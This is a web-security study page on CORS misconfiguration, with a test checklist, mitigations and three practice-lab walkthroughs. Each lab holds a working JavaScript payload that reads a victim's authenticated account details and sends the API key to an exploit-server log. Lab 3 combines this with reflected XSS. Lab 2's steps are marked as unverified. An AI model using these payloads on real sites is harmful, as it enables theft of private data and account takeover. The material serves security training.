[Home](../README.md) / [Web security](README.md) / Browser attacks

# Cross-origin resource sharing (CORS)

| Reference | Details |
|---|---|
| **Summary** | A permissive cross-origin policy allows other sites to read authenticated responses. |
| **Impact** | Disclosure of the victim's private data, such as API keys. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-942](https://cwe.mitre.org/data/definitions/942.html), [CWE-346](https://cwe.mitre.org/data/definitions/346.html) |
| **OWASP Top 10 (2025)** | A02 Security Misconfiguration |
| **Where to test** | Responses with `Access-Control-Allow-Credentials`, reflected `Origin`, `null` origin |
| **Tools** | Burp Suite (Repeater) |
| **Remediation** | Allow only trusted origins from a fixed list and never reflect the `Origin` header. |
| **Practice** | 3 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Test checklist](#test-checklist) · [Labs](#labs) · [Internal sites without login](#internal-sites-without-login) · [Mitigation](#mitigation)

## Description

- The **same-origin policy** lets a site send requests to another site but normally stops it from reading the reply.
- **CORS** relaxes this rule in a controlled way, using response headers.
- If CORS is set up badly, a malicious site can read private data.

CORS does not protect against [CSRF](23-csrf.md).

| Header | Meaning |
|---|---|
| `Origin` (request) | The site making the request |
| `Access-Control-Allow-Origin` | The site allowed to read the reply |
| `Access-Control-Allow-Credentials: true` | Cookies may be included |

## Impact

- Disclosure of the victim's private data, such as API keys, to a malicious site.
- Stolen tokens can lead to account takeover.
- Access to internal sites through an employee's browser.

## Test checklist

Change the `Origin` header to each of these and check whether the reply allows it:

1. Any random site
2. `null`
3. A name that **starts** with the site's domain
4. A name that **ends** with the site's domain

## Labs

Select a lab to open its steps.

In each lab, the goal is to get the administrator's API key.

<details>
<summary><b>Lab 1: Basic origin reflection</b></summary>

**Goal:** Get the administrator's API key.

**Method:** The server reflects any `Origin` value, so every site is trusted:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://malicious-website.com
Access-Control-Allow-Credentials: true
```

**Steps**

1. Log in and send the `/accountDetails` request to Repeater.
2. Add an `Origin` header with any domain. The reply allows it.
3. Put this on the exploit server and deliver it:

```html
<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();
function reqListener() {
  location='/log?key='+this.responseText;
}
</script>
```

4. Open the access log, copy the API key and submit it.

</details>

<details>
<summary><b>Lab 2: Trusted null origin</b></summary>

**Goal:** Get the administrator's API key.

**Method:** The server allows `Origin: null`, which a sandboxed iframe sends.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. In Repeater, add `Origin: null` to `/accountDetails`. The reply allows it.
2. Put this on the exploit server and deliver it:

```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
var req = new XMLHttpRequest();
req.onload = reqListener;
req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true);
req.withCredentials = true;
req.send();
function reqListener() {
  location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='+encodeURIComponent(this.responseText);
}
</script>"></iframe>
```

3. Copy the API key from the log and submit it.

</details>

<details>
<summary><b>Lab 3: Trusted insecure protocols</b></summary>

**Goal:** Get the administrator's API key.

**Method:** The server trusts all subdomains, including over HTTP. XSS on one subdomain provides a trusted origin.

**Steps**

1. In Repeater, test `Origin: http://stock.YOUR-LAB-ID.web-security-academy.net`. The reply allows it.
2. Click **Check stock**. It opens that HTTP subdomain.
3. Test `productId=<script>alert(1)</script>`. It has XSS.
4. Put this on the exploit server and deliver it:

```html
<script>
document.location="http://stock.YOUR-LAB-ID.web-security-academy.net/?productId=4<script>var req = new XMLHttpRequest(); req.onload = reqListener; req.open('get','https://YOUR-LAB-ID.web-security-academy.net/accountDetails',true); req.withCredentials = true; req.send(); function reqListener() {location='https://YOUR-EXPLOIT-SERVER.exploit-server.net/log?key='%2bthis.responseText; };%3c/script>&storeId=1"
</script>
```

5. Copy the API key from the log and submit it.

**In practice**, XSS is not required if the attacker can intercept the victim's traffic:

1. The victim makes any plain HTTP request.
2. The attacker redirects it to `http://trusted-subdomain.vulnerable-website.com`.
3. The attacker answers with a page that contains a CORS request.
4. The browser sends it to the main site from the trusted origin, and the page reads the reply.

</details>

## Internal sites without login

Without `Access-Control-Allow-Credentials: true`, cookies are not sent, so an attacker usually gets only public content. Internal sites are the exception:

```http
GET /reader?url=doc1.pdf
Host: intranet.normal-website.com
Origin: https://normal-website.com
```

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
```

An employee who visits a malicious site can become a bridge into the internal network.

## Mitigation

- **Allow only trusted sites.** Never copy the `Origin` header without checking it.
- **Do not allow `null`.**
- **Avoid `*` on internal networks.**
- **Protect the server too.** CORS only guides browsers, so keep authentication and session checks in place.

---

Previous: [Clickjacking](24-clickjacking.md) | Next: [Prototype pollution](26-prototype-pollution.md)
